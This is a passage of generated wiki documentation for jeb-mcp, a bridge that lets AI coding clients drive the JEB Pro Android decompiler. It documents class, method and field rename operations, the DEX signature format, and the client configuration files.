- [jeb-mcp/src/jeb_mcp/MCP.py:758]() - Calls `clazz.setName()` to mutate the class name

**Example**:
```python
# Rename an obfuscated class to something meaningful
result = rename_class_name(
    "/path/to/app.apk",
    "Lcom/example/a;",
    "NetworkManager"
)
# Result: Lcom/example/NetworkManager;
```

**Sources**: [jeb-mcp/src/jeb_mcp/MCP.py:743-759](), [jeb-mcp/src/jeb_mcp/server_generated.py:210-233]()

### rename_method_name

```python
def rename_method_name(filepath, class_signature, method_signature, new_method_name) -> bool
```

Renames a method within a specific class by changing its name while preserving parameter and return types.

**Parameters**:
- `filepath`: Full absolute path to the APK file
- `class_signature`: Fully-qualified class signature (e.g., `Lcom/example/MainActivity;`)
- `method_signature`: Fully-qualified method signature (e.g., `Lcom/example/MainActivity;->a(I)V`)
- `new_method_name`: New simple method name without parameters (e.g., `setUserId`)

**Implementation Details**:

The implementation iterates through all methods in the class to find a signature match:

```mermaid
flowchart TD
    Start["rename_method_name called"] --> Load["getOrLoadApk(filepath)"]
    Load --> GetClass["clazz = codeUnit.getClass(class_signature)"]
    GetClass --> CheckClass{"clazz is None?"}
    CheckClass -->|Yes| RetFalse["return False"]
    CheckClass -->|No| IterMethods["for method in clazz.getMethods()"]
    IterMethods --> CheckSig{"method.getSignature()<br/>== method_signature?"}
    CheckSig -->|No| IterMethods
    CheckSig -->|Yes| Rename["method.setName(new_method_name)"]
    Rename --> Break["break"]
    Break --> RetTrue["return True"]
```

**JEB API Usage**:
- [jeb-mcp/src/jeb_mcp/MCP.py:774-777]() - Retrieves class via `codeUnit.getClass()`
- [jeb-mcp/src/jeb_mcp/MCP.py:777-783]() - Iterates methods and calls `method.setName()`

**Example**:
```python
# Rename an obfuscated method
result = rename_method_name(
    "/path/to/app.apk",
    "Lcom/example/NetworkManager;",
    "Lcom/example/NetworkManager;->a(Ljava/lang/String;)Z",
    "sendRequest"
)
# Result: Lcom/example/NetworkManager;->sendRequest(Ljava/lang/String;)Z
```

**Sources**: [jeb-mcp/src/jeb_mcp/MCP.py:762-784](), [jeb-mcp/src/jeb_mcp/server_generated.py:236-268]()

### rename_class_field

```python
def rename_class_field(filepath, class_signature, field_signature, new_field_name) -> bool
```

Renames a field within a specific class by changing its name while preserving the field type.

**Parameters**:
- `filepath`: Full absolute path to the APK file
- `class_signature`: Fully-qualified class signature (e.g., `Lcom/example/Config;`)
- `field_signature`: Fully-qualified field signature (e.g., `Lcom/example/Config;->a:Z`)
- `new_field_name`: New simple field name without type (e.g., `isDebugEnabled`)

**Implementation Details**:

Similar to `rename_method_name`, this iterates through all fields to find a match:

```mermaid
flowchart TD
    Start["rename_class_field called"] --> Load["getOrLoadApk(filepath)"]
    Load --> GetClass["clazz = codeUnit.getClass(class_signature)"]
    GetClass --> CheckClass{"clazz is None?"}
    CheckClass -->|Yes| RetFalse["return False"]
    CheckClass -->|No| GetFields["dex_field = clazz.getFields()"]
    GetFields --> IterFields["for field in dex_field"]
    IterFields --> CheckSig{"field.getSignature()<br/>== field_signature?"}
    CheckSig -->|No| IterFields
    CheckSig -->|Yes| Rename["field.setName(new_field_name)"]
    Rename --> Break["break"]
    Break --> RetTrue["return True"]
```

**JEB API Usage**:
- [jeb-mcp/src/jeb_mcp/MCP.py:798-801]() - Retrieves class via `codeUnit.getClass()`
- [jeb-mcp/src/jeb_mcp/MCP.py:803-810]() - Iterates fields and calls `field.setName()`

**Example**:
```python
# Rename an obfuscated field
result = rename_class_field(
    "/path/to/app.apk",
    "Lcom/example/Config;",
    "Lcom/example/Config;->a:Z",
    "isDebugEnabled"
)
# Result: Lcom/example/Config;->isDebugEnabled:Z
```

**Sources**: [jeb-mcp/src/jeb_mcp/MCP.py:787-811](), [jeb-mcp/src/jeb_mcp/server_generated.py:271-302]()

## Code Entity Mapping

The following diagram maps natural language concepts to specific code entities:

```mermaid
graph TB
    subgraph "Natural Language Space"
        RenameOp["Refactoring<br/>Operations"]
        ClassRename["Rename Class"]
        MethodRename["Rename Method"]
        FieldRename["Rename Field"]
    end
    
    subgraph "FastMCP Server (server_generated.py)"
        Tool1["@mcp.tool()<br/>rename_class_name"]
        Tool2["@mcp.tool()<br/>rename_method_name"]
        Tool3["@mcp.tool()<br/>rename_class_field"]
        JSONRPC["make_jsonrpc_request()"]
    end
    
    subgraph "JEB Plugin (MCP.py)"
        RPC1["@jsonrpc<br/>rename_class_name"]
        RPC2["@jsonrpc<br/>rename_method_name"]
        RPC3["@jsonrpc<br/>rename_class_field"]
        GetOrLoad["getOrLoadApk()"]
    end
    
    subgraph "JEB Core APIs"
        IDexUnit["IDexUnit"]
        IClass["IClass.setName()"]
        IMethod["IMethod.setName()"]
        IField["IField.setName()"]
    end
    
    RenameOp --> ClassRename
    RenameOp --> MethodRename
    RenameOp --> FieldRename
    
    ClassRename --> Tool1
    MethodRename --> Tool2
    FieldRename --> Tool3
    
    Tool1 --> JSONRPC
    Tool2 --> JSONRPC
    Tool3 --> JSONRPC
    
    JSONRPC --> RPC1
    JSONRPC --> RPC2
    JSONRPC --> RPC3
    
    RPC1 --> GetOrLoad
    RPC2 --> GetOrLoad
    RPC3 --> GetOrLoad
    
    GetOrLoad --> IDexUnit
    
    RPC1 --> IClass
    RPC2 --> IMethod
    RPC3 --> IField
```

**Sources**: [jeb-mcp/src/jeb_mcp/server_generated.py:210-302](), [jeb-mcp/src/jeb_mcp/MCP.py:743-811]()

## Error Handling and Edge Cases

### Validation Behavior

All refactoring operations follow a consistent validation pattern:

| Validation Check | Behavior |
|------------------|----------|
| `filepath` is empty | Return `False` |
| `class_signature` is empty | Return `False` |
| APK file not found | Exception raised by `getOrLoadApk()` |
| APK loading fails | Return `False` (apk is `None`) |
| Class not found | Return `False` |
| Method not found | Return `True` (no-op, loop completes) |
| Field not found | Return `True` (no-op, loop completes) |

**Important Note**: `rename_method_name` and `rename_class_field` return `True` even if no matching method/field is found, because they successfully iterate through all items without finding a match. This is not considered an error condition.

**Sources**: [jeb-mcp/src/jeb_mcp/MCP.py:745-747](), [jeb-mcp/src/jeb_mcp/MCP.py:766-768](), [jeb-mcp/src/jeb_mcp/MCP.py:791-793]()

### Debug Logging

The implementation includes debug print statements for tracing rename operations:

- [jeb-mcp/src/jeb_mcp/MCP.py:757]() - Logs class rename: `"rename class: {old_name} to {new_name}"`
- [jeb-mcp/src/jeb_mcp/MCP.py:779]() - Logs method signature comparison
- [jeb-mcp/src/jeb_mcp/MCP.py:781]() - Logs method rename
- [jeb-mcp/src/jeb_mcp/MCP.py:806]() - Logs field signature comparison
- [jeb-mcp/src/jeb_mcp/MCP.py:808]() - Logs field rename

These logs appear in the JEB Pro console when the plugin executes rename operations.

**Sources**: [jeb-mcp/src/jeb_mcp/MCP.py:757](), [jeb-mcp/src/jeb_mcp/MCP.py:779-781](), [jeb-mcp/src/jeb_mcp/MCP.py:806-808]()

## Persistence and Side Effects

### In-Memory Modifications

All rename operations modify JEB Pro's **in-memory representation** of the APK:

- Changes are immediately visible in subsequent API calls (e.g., `get_class_decompiled_code` will show the new name)
- The original APK file on disk is **not modified**
- Changes persist for the lifetime of the loaded artifact in the `artifactQueue`

### Artifact Cache Interaction

Renamed elements interact with the [APK Artifact Management](#2.3) system:

- Maximum 10 APKs are cached via the FIFO `artifactQueue` ([jeb-mcp/src/jeb_mcp/MCP.py:355]())
- When an APK is unloaded due to cache eviction, all renames are lost
- Reloading the same APK starts with the original names from disk

**Sources**: [jeb-mcp/src/jeb_mcp/MCP.py:355-403]()

## Practical Usage Patterns

### Workflow: Batch Renaming

The following workflow demonstrates a common pattern for improving code readability:

```mermaid
sequenceDiagram
    participant AI as "AI Agent<br/>(Cline/RooCode)"
    participant API as "jebmcp API"
    participant JEB as "JEB Pro"
    
    AI->>API: "get_class_decompiled_code(path, 'Lcom/example/a;')"
    API-->>AI: "Obfuscated code with methods b(), c(), d()"
    AI->>AI: "Analyze code patterns"
    
    AI->>API: "rename_class_name(path, 'Lcom/example/a;', 'HttpClient')"
    API->>JEB: "clazz.setName('HttpClient')"
    API-->>AI: "true"
    
    AI->>API: "rename_method_name(path, 'Lcom/example/HttpClient;',<br/>'Lcom/example/HttpClient;->b(Ljava/lang/String;)V', 'sendRequest')"
    API->>JEB: "method.setName('sendRequest')"
    API-->>AI: "true"
    
    AI->>API: "get_class_decompiled_code(path, 'Lcom/example/HttpClient;')"
    API-->>AI: "Improved code with sendRequest() visible"
    
    Note over AI: "Continue analyzing with better names"
```

**Sources**: [jeb-mcp/src/jeb_mcp/MCP.py:743-811]()

### Integration with Analysis Tools

Refactoring operations are designed to work in conjunction with read-only operations:

1. **Discovery**: Use `get_all_exported_activities()` to find entry points
2. **Analysis**: Use `get_method_decompiled_code()` to understand code
3. **Refactoring**: Use `rename_class_name()`, `rename_method_name()` to clarify purpose
4. **Re-analysis**: Use `get_method_callers()` to trace updated names through codebase

For complete workflow examples, see [Automated Refactoring](#7.2).

**Sources**: [jeb-mcp/src/jeb_mcp/server_generated.py:210-302]()

## Signature Format Quick Reference

| Element Type | Signature Format | New Name Format | Example |
|--------------|------------------|-----------------|---------|
| Class | `L<package>/<class>;` | Simple name only | `Lcom/example/Foo;` → `"MyClass"` |
| Method | `L<package>/<class>;-><method>(<params>)<return>` | Simple name only | `Lcom/example/Foo;->bar()V` → `"doWork"` |
| Field | `L<package>/<class>;-><field>:<type>` | Simple name only | `Lcom/example/Foo;->x:I` → `"userId"` |

For comprehensive signature format documentation, see [Signature Format Reference](#4.7).

**Sources**: [jeb-mcp/src/jeb_mcp/server_generated.py:210-302]()

---

# Page: Signature Format Reference

# Signature Format Reference

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [jeb-mcp/src/jeb_mcp/server_generated.py](jeb-mcp/src/jeb_mcp/server_generated.py)

</details>



This document provides a comprehensive reference for the **Java-style internal address format** used throughout the jebmcp API to identify packages, classes, methods, and fields in Android DEX files. All API methods that operate on specific code entities require signatures in this format.

For information about the API methods themselves and their parameters, see [API Reference](#4). For examples of using these signatures in practice, see [Code Decompilation](#4.3) and [Refactoring Operations](#4.6).

---

## Purpose and Scope

The jebmcp system uses **DEX internal address notation** to uniquely identify code elements within Android APK files. This notation is:

- **Unambiguous**: Each signature uniquely identifies a single code element
- **Language-agnostic**: Based on JVM bytecode conventions, independent of source code formatting
- **Consistent**: Used uniformly across all API methods

All API methods that accept `class_signature`, `method_signature`, or `field_signature` parameters require this format. Incorrect signature format is the most common cause of API call failures.

**Sources**: [jeb-mcp/src/jeb_mcp/server_generated.py:80-89]()

---

## Signature Component Overview

DEX internal addresses consist of four distinct component types, each with specific syntax rules:

| Component Type | Format | Example | Terminator |
|---------------|--------|---------|------------|
| Package | `L` + path + `/` | `Lcom/abc/` | Forward slash |
| Class/Type | `L` + path + `;` | `Lcom/abc/Foo;` | Semicolon |
| Method | class + `->` + name + params + return | `Lcom/abc/Foo;->bar(I)V` | None |
| Field | class + `->` + name + `:` + type | `Lcom/abc/Foo;->flag1:Z` | None |

All signatures are **case-sensitive** and use **forward slashes** (not dots) as package separators.

**Sources**: [jeb-mcp/src/jeb_mcp/server_generated.py:80-89](), [jeb-mcp/src/jeb_mcp/server_generated.py:104-110]()

---

## Method Signature Anatomy

```mermaid
graph LR
    SIG["Lcom/abc/Foo;->bar(I[JLjava/lang/String;)V"]
    
    CLASS["Lcom/abc/Foo;"]
    ARROW["->"]
    NAME["bar"]
    PARAMS["(I[JLjava/lang/String;)"]
    RETURN["V"]
    
    SIG --> CLASS
    SIG --> ARROW
    SIG --> NAME
    SIG --> PARAMS
    SIG --> RETURN
    
    CLASS --> PKG["Package: com/abc/"]
    CLASS --> CLSNAME["Class name: Foo"]
    CLASS --> SEMI["Terminator: ;"]
    
    PARAMS --> P1["int (I)"]
    PARAMS --> P2["long array ([J)"]
    PARAMS --> P3["String object (Ljava/lang/String;)"]
    
    RETURN --> VOID["void return (V)"]
```

**Anatomy of a method signature**

The complete method signature format is:
```
Lpackage/path/ClassName;->methodName(ParamType1ParamType2...)ReturnType
```

Key points:
- No spaces anywhere in the signature
- Parameters are **concatenated** without delimiters inside parentheses
- The class signature portion ends with `;` before `->`
- Array types use `[` prefix (can be multi-dimensional like `[[I`)

**Sources**: [jeb-mcp/src/jeb_mcp/server_generated.py:74-93]()

---

## Package Signatures

Package signatures identify a package namespace without specifying a class.

### Format
```
Lpackage/subpackage/
```

### Rules
- Always starts with `L`
- Uses forward slashes `/` as separators (not dots)
- Always ends with a forward slash `/`
- No semicolon terminator

### Examples

| Java Package | Internal Signature |
|-------------|-------------------|
| `com.example` | `Lcom/example/` |
| `com.example.myapp` | `Lcom/example/myapp/` |
| `android.app` | `Landroid/app/` |
| Default package | `L/` |

**Sources**: [jeb-mcp/src/jeb_mcp/server_generated.py:82]()

---

## Class/Type Signatures

Class signatures uniquely identify a type within a DEX file.

### Format
```
Lpackage/path/ClassName;
```

### Rules
- Always starts with `L`
- Package path uses forward slashes `/`
- Always ends with semicolon `;`
- Inner classes use `$` separator: `Lcom/example/Outer$Inner;`

### Examples

| Java Class | Internal Signature |
|-----------|-------------------|
| `com.example.MainActivity` | `Lcom/example/MainActivity;` |
| `java.lang.String` | `Ljava/lang/String;` |
| `android.view.View` | `Landroid/view/View;` |
| `com.example.Outer.Inner` | `Lcom/example/Outer$Inner;` |
| Class in default package | `LMyClass;` |

### Special Cases

**Inner Classes**: Use `$` to separate outer and inner class names:
```
Lcom/example/MyActivity$MyAdapter;
```

**Anonymous Classes**: Numbered with `$` separator:
```
Lcom/example/MyActivity$1;
Lcom/example/MyActivity$2;
```

**Sources**: [jeb-mcp/src/jeb_mcp/server_generated.py:99-101](), [jeb-mcp/src/jeb_mcp/server_generated.py:158]()

---

## Method Signatures

Method signatures identify a specific method within a class, including its parameter types and return type.

### Format
```
Lpackage/path/ClassName;->methodName(ParamType1ParamType2...)ReturnType
```

### Rules
- Starts with complete class signature (ending in `;`)
- Followed by `->` (arrow separator)
- Method name is the simple name (no package)
- Parameters enclosed in parentheses `( )`
- Parameters are **concatenated** with no delimiters
- Return type follows immediately after closing parenthesis
- Constructors use `<init>` as the method name
- Static initializers use `<clinit>` as the method name

### Examples

| Java Method Declaration | Internal Signature |
|------------------------|-------------------|
| `void foo()` | `Lcom/example/MyClass;->foo()V` |
| `int bar(String s)` | `Lcom/example/MyClass;->bar(Ljava/lang/String;)I` |
| `String getName()` | `Lcom/example/MyClass;->getName()Ljava/lang/String;` |
| `void process(int x, long[] arr, String msg)` | `Lcom/example/MyClass;->process(I[JLjava/lang/String;)V` |
| `MyClass(String name)` | `Lcom/example/MyClass;-><init>(Ljava/lang/String;)V` |
| `static { ... }` | `Lcom/example/MyClass;-><clinit>()V` |

### Parameter Ordering

Parameters must appear in the exact order they are declared, with their type descriptors concatenated:

```java
// Java method
public String combine(int count, boolean flag, String[] items)

// Internal signature
Lcom/example/MyClass;->combine(IZ[Ljava/lang/String;)Ljava/lang/String;
                                 ^  ^  ^^^^^^^^^^^^^^^^  ^^^^^^^^^^^^^^^
                                 |  |         |               |
                                int |    String array    String return
                                  boolean
```

**Sources**: [jeb-mcp/src/jeb_mcp/server_generated.py:74-77](), [jeb-mcp/src/jeb_mcp/server_generated.py:124-126](), [jeb-mcp/src/jeb_mcp/server_generated.py:242-245]()

---

## Field Signatures

Field signatures identify a specific field within a class.

### Format
```
Lpackage/path/ClassName;->fieldName:FieldType
```

### Rules
- Starts with complete class signature (ending in `;`)
- Followed by `->` (arrow separator)
- Field name is the simple name
- Colon `:` separates name from type
- Field type uses type descriptor notation

### Examples

| Java Field Declaration | Internal Signature |
|-----------------------|-------------------|
| `boolean isActive;` | `Lcom/example/MyClass;->isActive:Z` |
| `int count;` | `Lcom/example/MyClass;->count:I` |
| `String name;` | `Lcom/example/MyClass;->name:Ljava/lang/String;` |
| `int[] data;` | `Lcom/example/MyClass;->data:[I` |
| `Object[][] matrix;` | `Lcom/example/MyClass;->matrix:[[Ljava/lang/Object;` |

**Sources**: [jeb-mcp/src/jeb_mcp/server_generated.py:85](), [jeb-mcp/src/jeb_mcp/server_generated.py:277-280]()

---

## Type Descriptor Reference

Type descriptors are single-character codes or class signatures used to represent Java types in method and field signatures.

### Primitive Types

| Java Type | Descriptor | Example Usage |
|-----------|-----------|---------------|
| `void` | `V` | Return type only: `()V` |
| `boolean` | `Z` | `(Z)V` |
| `byte` | `B` | `(B)I` |
| `char` | `C` | `(C)V` |
| `short` | `S` | `(S)I` |
| `int` | `I` | `(I)V` |
| `long` | `J` | `(J)V` |
| `float` | `F` | `(F)D` |
| `double` | `D` | `(D)V` |

### Object Types

Object types use the full class signature format:
```
Lpackage/path/ClassName;
```

Examples:
- `java.lang.String` → `Ljava/lang/String;`
- `android.os.Bundle` → `Landroid/os/Bundle;`
- `com.example.MyClass` → `Lcom/example/MyClass;`

### Array Types

Array types use `[` prefix before the element type descriptor:

| Java Type | Descriptor |
|-----------|-----------|
| `int[]` | `[I` |
| `String[]` | `[Ljava/lang/String;` |
| `boolean[][]` | `[[Z` |
| `Object[][][]` | `[[[Ljava/lang/Object;` |

Each dimension adds one `[` prefix.

**Sources**: [jeb-mcp/src/jeb_mcp/server_generated.py:76]()

---

## Type Descriptor Mapping

```mermaid
graph TB
    subgraph Primitives["Primitive Types"]
        Z["boolean → Z"]
        B["byte → B"]
        C["char → C"]
        S["short → S"]
        I["int → I"]
        J["long → J"]
        F["float → F"]
        D["double → D"]
        V["void → V (return only)"]
    end
    
    subgraph Objects["Object Types"]
        OBJ["ClassName → LpackagePath/ClassName;"]
        STR["String → Ljava/lang/String;"]
        BUNDLE["Bundle → Landroid/os/Bundle;"]
    end
    
    subgraph Arrays["Array Types"]
        ARR1["int[] → [I"]
        ARR2["String[] → [Ljava/lang/String;"]
        ARR3["int[][] → [[I"]
    end
    
    subgraph Example["Example Method"]
        JAVAMETHOD["Java: void foo(int x, String s, boolean[] flags)"]
        SIGNATURE["Signature: Lcom/Cls;->foo(ILjava/lang/String;[Z)V"]
    end
    
    JAVAMETHOD --> SIGNATURE
```

**Type descriptor mapping from Java types to internal notation**

**Sources**: [jeb-mcp/src/jeb_mcp/server_generated.py:80-89]()

---

## Complete Signature Examples

### Example 1: Simple Method

```java
package com.example.myapp;

public class Calculator {
    public int add(int a, int b) {
        return a + b;
    }
}
```

**Class signature**: `Lcom/example/myapp/Calculator;`

**Method signature**: `Lcom/example/myapp/Calculator;->add(II)I`

Breakdown:
- Class: `Lcom/example/myapp/Calculator;`
- Arrow: `->`
- Method name: `add`
- Parameters: `(II)` (two ints)
- Return: `I` (int)

---

### Example 2: Complex Method with Arrays and Objects

```java
package com.android.app;

public class DataProcessor {
    public String[] process(int count, boolean[] flags, String message) {
        // ...
    }
}
```

**Method signature**: `Lcom/android/app/DataProcessor;->process(I[ZLjava/lang/String;)[Ljava/lang/String;`

Breakdown:
- Class: `Lcom/android/app/DataProcessor;`
- Arrow: `->`
- Method name: `process`
- Parameters: `(I[ZLjava/lang/String;)`
  - `I` (int count)
  - `[Z` (boolean[] flags)
  - `Ljava/lang/String;` (String message)
- Return: `[Ljava/lang/String;` (String array)

---

### Example 3: Constructor

```java
package com.example;

public class User {
    private String name;
    private int age;
    
    public User(String name, int age) {
        this.name = name;
        this.age = age;
    }
}
```

**Constructor signature**: `Lcom/example/User;-><init>(Ljava/lang/String;I)V`

Breakdown:
- Class: `Lcom/example/User;`
- Arrow: `->`
- Method name: `<init>` (constructor special name)
- Parameters: `(Ljava/lang/String;I)`
- Return: `V` (constructors always return void)

---

### Example 4: Field Signatures

```java
package com.example;

public class Config {
    private boolean enabled;
    private int maxRetries;
    private String[] servers;
}
```

**Field signatures**:
- `Lcom/example/Config;->enabled:Z`
- `Lcom/example/Config;->maxRetries:I`
- `Lcom/example/Config;->servers:[Ljava/lang/String;`

---

### Example 5: Inner Class Method

```java
package com.example.activity;

public class MainActivity extends Activity {
    private class ViewHolder {
        public void bind(String text) {
            // ...
        }
    }
}
```

**Method signature**: `Lcom/example/activity/MainActivity$ViewHolder;->bind(Ljava/lang/String;)V`

Note the `$` separator for the inner class.

**Sources**: [jeb-mcp/src/jeb_mcp/server_generated.py:72-118]()

---

## Usage in API Methods

The following API methods require signature parameters in this format:

### Methods Requiring Class Signatures

| API Method | Parameter Name | Example Value |
|-----------|---------------|---------------|
| `get_class_decompiled_code` | `class_signature` | `Lcom/example/MainActivity;` |
| `get_superclass` | `class_signature` | `Lcom/example/MyClass;` |
| `get_interfaces` | `class_signature` | `Lcom/example/MyClass;` |
| `get_class_methods` | `class_signature` | `Lcom/example/MyClass;` |
| `get_class_fields` | `class_signature` | `Lcom/example/MyClass;` |
| `rename_class_name` | `class_signature` | `Lcom/example/MyClass;` |

### Methods Requiring Method Signatures

| API Method | Parameter Name | Example Value |
|-----------|---------------|---------------|
| `get_method_decompiled_code` | `method_signature` | `Lcom/example/Cls;->foo(I)V` |
| `get_method_callers` | `method_signature` | `Lcom/example/Cls;->bar()Z` |
| `get_method_overrides` | `method_signature` | `Lcom/example/Cls;->onCreate()V` |
| `rename_method_name` | `method_signature` | `Lcom/example/Cls;->process(I)V` |

### Methods Requiring Field Signatures

| API Method | Parameter Name | Example Value |
|-----------|---------------|---------------|
| `rename_class_field` | `field_signature` | `Lcom/example/Cls;->flag:Z` |

**Sources**: [jeb-mcp/src/jeb_mcp/server_generated.py:1-303]()

---

## Common Patterns and Pitfalls

### ✓ Correct Patterns

```
✓ Lcom/example/MyClass;
✓ Lcom/example/MyClass;->method()V
✓ Lcom/example/MyClass;->method(ILjava/lang/String;)V
✓ Lcom/example/Outer$Inner;
✓ Lcom/example/MyClass;->field:I
```

### ✗ Common Mistakes

```
✗ com.example.MyClass (missing L prefix and ; terminator)
✗ Lcom.example.MyClass; (using dots instead of slashes)
✗ Lcom/example/MyClass (missing semicolon terminator)
✗ Lcom/example/MyClass;->method(int)void (using Java syntax)
✗ Lcom/example/MyClass;->method (I) V (spaces in signature)
✗ Lcom/example/MyClass->method()V (missing semicolon before arrow)
✗ Lcom/example/Outer.Inner; (using dot instead of $ for inner class)
```

### Debugging Invalid Signatures

When an API call fails with a signature error:

1. **Check the class terminator**: Class signatures must end with `;`
2. **Verify package separators**: Use `/` not `.`
3. **Remove all spaces**: Signatures contain no whitespace
4. **Check parameter concatenation**: Parameters are concatenated directly: `(IZ)` not `(I, Z)`
5. **Verify type descriptors**: Use `I` not `int`, `Z` not `boolean`, etc.
6. **Confirm inner class separator**: Use `$` not `.` for inner classes

### Obtaining Correct Signatures

The most reliable way to obtain correct signatures is to use the introspection methods:

1. Use `get_class_methods` to retrieve all method signatures for a class
2. Use `get_class_fields` to retrieve all field signatures for a class
3. Copy the exact signature strings returned by these methods

Example workflow:
```python
# Step 1: Get all methods in a class
methods = get_class_methods(filepath, "Lcom/example/MyClass;")

# Step 2: Find the method you want
target_method = next(m for m in methods if "processData" in m)

# Step 3: Use the exact signature
code = get_method_decompiled_code(filepath, target_method)
```

**Sources**: [jeb-mcp/src/jeb_mcp/server_generated.py:183-207]()

---

## Signature Format Quick Reference

```mermaid
graph TB
    subgraph Components["Signature Components"]
        PKG["Package: Lcom/abc/"]
        CLS["Class: Lcom/abc/Foo;"]
        MTH["Method: Lcom/abc/Foo;->bar(I)V"]
        FLD["Field: Lcom/abc/Foo;->flag:Z"]
    end
    
    subgraph Rules["Syntax Rules"]
        R1["Always use forward slashes (/)"]
        R2["No spaces anywhere"]
        R3["Class signatures end with ;"]
        R4["Use -> for member separator"]
        R5["Use $ for inner classes"]
    end
    
    subgraph Types["Type Descriptors"]
        T1["Primitives: Z B C S I J F D V"]
        T2["Objects: Lpackage/Class;"]
        T3["Arrays: [ElementType"]
    end
    
    subgraph Methods["Method Components"]
        M1["Name: simple name or <init>"]
        M2["Params: (Type1Type2...)"]
        M3["Return: Type after )"]
    end
    
    Components --> Rules
    Components --> Types
    MTH --> Methods
```

**Signature format component relationships**

---

## Summary

The DEX internal address format is the universal addressing scheme for all code entities in Android bytecode:

- **Packages** end with `/`
- **Classes** end with `;`
- **Methods** use `->` separator with parameter and return type descriptors
- **Fields** use `->` and `:` separators with type descriptor
- **Type descriptors** are single characters for primitives, `Lpath;` for objects, `[` prefix for arrays

All jebmcp API methods that operate on specific code entities require signatures in this exact format. Use the introspection methods (`get_class_methods`, `get_class_fields`) to obtain correct signatures when constructing API calls programmatically.

**Sources**: [jeb-mcp/src/jeb_mcp/server_generated.py:1-303]()

---

# Page: Client Configuration

# Client Configuration

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [.roo/mcp.json](.roo/mcp.json)
- [README.md](README.md)
- [sample_cline_mcp_settings.json](sample_cline_mcp_settings.json)

</details>



## Purpose and Scope

This page documents the configuration files used by external AI-powered clients (RooCode, Cline, Cursor) to connect to the jebmcp system. It covers the common JSON schema, server launch parameters, timeout settings, and permission models.

For specific setup instructions for each client, see:
- RooCode setup: [RooCode Configuration](#5.1)
- Cline setup: [Cline Configuration](#5.2)
- Schema field reference: [Configuration Schema Reference](#5.3)
- Permission system details: [Permission Model](#5.4)

For information about the FastMCP server that these configurations launch, see [FastMCP Server](#3).

---

## Configuration File Locations

Each client uses a JSON configuration file to specify how to launch and interact with the jebmcp MCP server:

| Client | Configuration File | Format |
|--------|-------------------|--------|
| RooCode | `.roo/mcp.json` | Project-level configuration |
| Cline | `sample_cline_mcp_settings.json` | User/project configuration |
| Cursor | Similar to Cline | User/project configuration |

**Configuration File Structure**

```mermaid
graph TB
    subgraph "Configuration File"
        ROOT["mcpServers object"]
        JEB["jeb server entry"]
        
        ROOT --> JEB
        
        subgraph "Server Entry Fields"
            CMD["command: 'uv'"]
            ARGS["args: ['--directory', 'jeb-mcp/src/jeb_mcp', 'run', 'server.py']"]
            TIMEOUT["timeout: 1800"]
            DISABLED["disabled: false"]
            AUTO["autoApprove: [method names]"]
            ALLOW["alwaysAllow: [method names]"]
        end
        
        JEB --> CMD
        JEB --> ARGS
        JEB --> TIMEOUT
        JEB --> DISABLED
        JEB --> AUTO
        JEB --> ALLOW
    end
    
    subgraph "Launched Process"
        UV["uv package manager"]
        SERVER["server.py FastMCP server"]
        STDIO["stdio transport"]
    end
    
    CMD --> UV
    ARGS --> UV
    UV --> SERVER
    SERVER --> STDIO
    
    subgraph "Client Process"
        CLIENT["RooCode/Cline/Cursor"]
        MCP_CLIENT["MCP client library"]
    end
    
    CLIENT --> MCP_CLIENT
    MCP_CLIENT <--> STDIO
```

Sources: [README.md:1-132](), [.roo/mcp.json:1-53](), [sample_cline_mcp_settings.json:1-34]()

---

## Common Configuration Schema

All clients use a similar JSON structure to configure the jebmcp server. The configuration is nested under the `mcpServers` object with a server name key (typically `"jeb"`).

**Basic Configuration Example**

```json
{
  "mcpServers": {
    "jeb": {
      "command": "uv",
      "args": [
        "--directory",
        "jeb-mcp/src/jeb_mcp",
        "run",
        "server.py"
      ],
      "timeout": 1800,
      "disabled": false,
      "autoApprove": [
        "ping",
        "check_connection",
        "get_manifest",
        "get_class_decompiled_code"
      ]
    }
  }
}
```

Sources: [.roo/mcp.json:1-53](), [sample_cline_mcp_settings.json:1-34]()

---

## Server Launch Configuration

### Command Field

The `command` field specifies the executable used to launch the FastMCP server. Both provided configurations use `"uv"`, the modern Python package manager.

```json
"command": "uv"
```

The `uv` command must be installed on the system and available in the PATH. See the uv installation guide at https://docs.astral.sh/uv/getting-started/installation/.

### Arguments Field

The `args` field specifies command-line arguments passed to `uv`. The standard configuration uses:

```json
"args": [
  "--directory",
  "jeb-mcp/src/jeb_mcp",
  "run",
  "server.py"
]
```

**Argument Breakdown:**

| Argument | Purpose |
|----------|---------|
| `--directory` | Sets the working directory for uv |
| `jeb-mcp/src/jeb_mcp` | Path to the directory containing `server.py` (relative to config file) |
| `run` | uv command to execute a Python script |
| `server.py` | The FastMCP server script to execute |

**Path Variations Between Clients:**

The directory path may vary depending on where the configuration file is located:

- RooCode (`.roo/mcp.json`): `"jeb-mcp/src/jeb_mcp"`
- Cline (`sample_cline_mcp_settings.json`): `"jebmcp/src/jeb_mcp"` (note the hyphen difference)

The path must be correct relative to the location of the configuration file.

**Server Launch Flow**

```mermaid
sequenceDiagram
    participant Client as "RooCode/Cline/Cursor"
    participant OS as "Operating System"
    participant UV as "uv process"
    participant Server as "server.py<br/>(FastMCP)"
    participant JEB as "JEB Plugin<br/>(localhost:16161)"
    
    Client->>OS: "Read mcpServers.jeb config"
    Client->>OS: "Spawn process: uv --directory jeb-mcp/src/jeb_mcp run server.py"
    OS->>UV: "Start uv with args"
    UV->>UV: "Change to jeb-mcp/src/jeb_mcp"
    UV->>UV: "Resolve Python environment"
    UV->>Server: "Execute server.py"
    Server->>Server: "Initialize FastMCP instance"
    Server->>Client: "Ready signal via stdio"
    
    Note over Client,Server: "Client and server communicate via stdio (JSON-RPC)"
    
    Client->>Server: "MCP tool call (stdio)"
    Server->>JEB: "HTTP POST to localhost:16161/mcp"
    JEB-->>Server: "JSON-RPC response"
    Server-->>Client: "MCP response (stdio)"
```

Sources: [README.md:56-106](), [.roo/mcp.json:1-53](), [sample_cline_mcp_settings.json:1-34]()

---

## Timeout Configuration

The `timeout` field specifies the maximum time (in seconds) to wait for the server to start before considering it failed.

```json
"timeout": 1800
```

**Timeout Value: 1800 seconds (30 minutes)**

This long timeout is necessary because:

1. **APK Loading**: Opening and parsing large APK files can take several minutes
2. **Decompilation**: Decompiling complex methods involves heavy computation
3. **Initial Analysis**: JEB Pro may perform extensive initial analysis on first load
4. **Multiple Operations**: Clients may perform batch operations that take extended time

**Timeout Behavior:**

- If the server fails to respond within 1800 seconds, the client considers it unresponsive
- The timeout applies to the initial server startup, not individual API calls
- Individual MCP tool calls may also have their own timeouts

